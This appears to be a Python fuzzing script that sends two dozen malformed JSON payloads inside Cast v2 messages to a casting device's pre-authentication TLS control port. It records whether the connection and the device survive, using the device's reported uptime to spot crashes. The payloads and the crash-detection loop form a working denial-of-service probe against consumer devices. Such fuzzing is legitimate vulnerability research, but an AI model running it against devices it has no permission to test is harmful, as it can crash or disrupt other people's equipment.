#!/usr/bin/env python3
"""Type-confusion fuzz of the INNER JSON of Cast v2 messages on the pre-auth control port.
For each payload: open one TLS socket, send the malformed inner JSON, then send a valid
GET_STATUS on the SAME socket 50 ms later. Socket surviving + status answered = handled.
Socket EOF/RST = daemon-level fault (uncaught C++/JS exception terminating the connection).
"""
import json, socket, ssl, struct, sys, time, urllib.request
DEV="192.168.9.96"
def _v(n):
    o=[]
    while n>0x7f: o.append((n&0x7f)|0x80); n>>=7
    o.append(n); return bytes(o)
def _f(num,wire,data):
    t=_v((num<<3)|wire)
    if wire==2: return t+_v(len(data))+data
    return t+_v(data)
def msg(ns,src,dst,payload,seq=0):
    pb=_f(1,0,0)+_f(2,2,src.encode())+_f(3,2,dst.encode())+_f(4,2,ns.encode())+_f(5,0,seq)+_f(6,2,payload.encode())
    return struct.pack(">I",len(pb))+pb
def conn():
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    ctx.set_ciphers("ALL:@SECLEVEL=0")
    try: ctx.options|=ssl.OP_LEGACY_SERVER_CONNECT
    except AttributeError: pass
    s=socket.create_connection((DEV,8009),timeout=10); return ctx.wrap_socket(s,server_hostname=DEV)
def rd(s,t=3):
    s.settimeout(t)
    try:
        h=s.recv(4)
        if len(h)<4: return None
        n=struct.unpack(">I",h)[0]; b=b""
        while len(b)<n:
            c=s.recv(n-len(b))
            if not c: return None
            b+=c
        return b
    except socket.timeout: return b"<timeout>"
    except Exception as e: return f"<{type(e).__name__}>"
def uptime():
    import ssl as _s
    ctx=_s.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=_s.CERT_NONE
    ctx.set_ciphers("DEFAULT@SECLEVEL=0")
    try:
        with urllib.request.urlopen(f"https://{DEV}:8443/setup/eureka_info",timeout=15,context=ctx) as r:
            return json.load(r).get("uptime")
    except Exception as e: return f"ERR:{e}"

J=lambda **kw: json.dumps(kw)
P={
 "j01_media_int":        J(type="LOAD",requestId=1,media=12345),
 "j02_media_list":       J(type="LOAD",requestId=2,media=[1,2,3]),
 "j03_media_null":       J(type="LOAD",requestId=3,media=None),
 "j04_reqid_str":        J(type="LOAD",requestId="bad_id",media={"contentId":"x"}),
 "j05_reqid_null":       J(type="LOAD",requestId=None,media={"contentId":"x"}),
 "j06_bool_content":     J(type="LOAD",requestId=4,media={"contentId":True,"contentType":[],"streamType":999}),
 "j07_contenttype_arr":  J(type="LOAD",requestId=5,media={"contentId":"x","contentType":{"a":1}}),
 "j08_time_1e308":       J(type="MEDIA",requestId=6,time=1e308,position=-1e308),
 "j09_queue_empty_idx1": J(type="QUEUE_LOAD",requestId=7,items=[],startIndex=1,repeatMode="REPEAT_ALL"),
 "j10_queue_neg_start":  J(type="QUEUE_LOAD",requestId=8,items=[],startIndex=-5,repeatMode=None),
 "j11_queue_int_items":  J(type="QUEUE_LOAD",requestId=9,items=5,startIndex=0),
 "j12_surrogate":        '{"type":"LOAD","requestId":10,"media":{"contentId":"\\ud800"}}',
 "j13_deep_nest":        '{"type":"LOAD","requestId":11,"media":{"contentId":"'+'{'*256+'"'*256+'}"}}',
 "j14_dup_keys":         '{"type":"LOAD","type":"GET_STATUS","requestId":12,"media":{"contentId":"a","contentId":"b"}}',
 "j15_type_int":         J(type=42,requestId=13,media={"contentId":"x"}),
 "j16_no_type":          J(requestId=14,media={"contentId":"x"}),
 "j17_huge_num":         J(type="LOAD",requestId=15,media={"contentId":"x","currentTime":2**63-1}),
 "j18_truncated":        '{"type":"LOAD","requestId":16,"media":{"contentId":"x"',
 "j19_notjson":          "not json at all \x00\x01\x02",
 "j20_utf8_overlong":    '{"type":"LOAD","requestId":17,"media":{"contentId":"\xff\xfe"}}',
 "j21_empty_obj":        "{}",
 "j22_array_root":       "[1,2,3]",
 "j23_streamtype_str":   J(type="LOAD",requestId=18,media={"contentId":"x","streamType":"BUFFERED","contentType":"video/mp4"}),
 "j24_autoplay_str":     J(type="LOAD",requestId=19,media={"contentId":"x","autoplay":"yes","currentTime":0}),
}
GOOD=msg("urn:x-cast:com.google.cast.tp.heartbeat","sender-0","receiver-0",
         J(type="PING") )
STATUS=msg("urn:x-cast:com.google.cast.receiver","sender-0","receiver-0",
           J(type="GET_STATUS",requestId=999))
res=[]
for name,payload in P.items():
    u0=uptime(); verdict=None; note=""
    try:
        s=conn()
        s.sendall(msg("urn:x-cast:com.google.cast.tp.media",  "sender-0","receiver-0",payload))
        time.sleep(0.05)
        s.sendall(STATUS)
        r=rd(s)
        s.sendall(GOOD); g=rd(s)
        # is the same socket still usable?
        alive = (g is not None and not str(g).startswith("<") ) or str(r)!="<EOF>"
        if r is None: verdict="EOF-AFTER-PAYLOAD"; note="socket closed by device"
        elif isinstance(r,str) and r.startswith("<"): verdict=f"NO-REPLY({r})"
        else:
            verdict="ALIVE" if (g is not None and not str(g).startswith("<")) else "DIED-ON-PING"
            note=(r[:60] if not isinstance(r,str) else r)
        s.close()
    except Exception as e:
        verdict="EXC"; note=type(e).__name__
    u1=uptime()
    crash = (u1 is None) or (isinstance(u0,float) and isinstance(u1,float) and u1<u0*0.5)
    res.append({"name":name,"verdict":verdict,"note":str(note)[:80],"uptime":u1,"crash":crash})
    print(f"[json] {name:20s} {str(verdict):18s} crash={crash} {str(note)[:60]}",flush=True)
    if crash: print("CRASH-OR-DEAD ON",name); break
    time.sleep(0.5)
json.dump(res,open("json_fuzz_results.json","w"),indent=1)
print("done", len(res))
